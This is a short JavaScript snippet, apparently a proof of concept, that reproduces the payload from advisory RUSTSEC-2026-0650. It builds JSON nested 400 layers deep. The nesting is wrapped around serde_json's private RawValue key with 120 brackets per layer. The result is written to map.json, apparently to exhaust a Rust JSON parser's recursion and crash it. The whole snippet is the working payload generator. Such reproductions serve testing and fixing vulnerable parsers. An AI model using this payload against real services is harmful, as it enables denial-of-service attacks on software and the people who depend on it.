// The payload from RUSTSEC-2026-0650, 400 layers deep.
let nested = "1";
for (let i = 0; i < 400; i++) {
  const text = ("[".repeat(120) + nested + "]".repeat(120))
    .replaceAll("\\", "\\u005c")
    .replaceAll('"', "\\u0022");
  nested = `{"$serde_json::private::RawValue":"${text}"}`;
}
Ende.writeTextFileSync("map.json", nested);
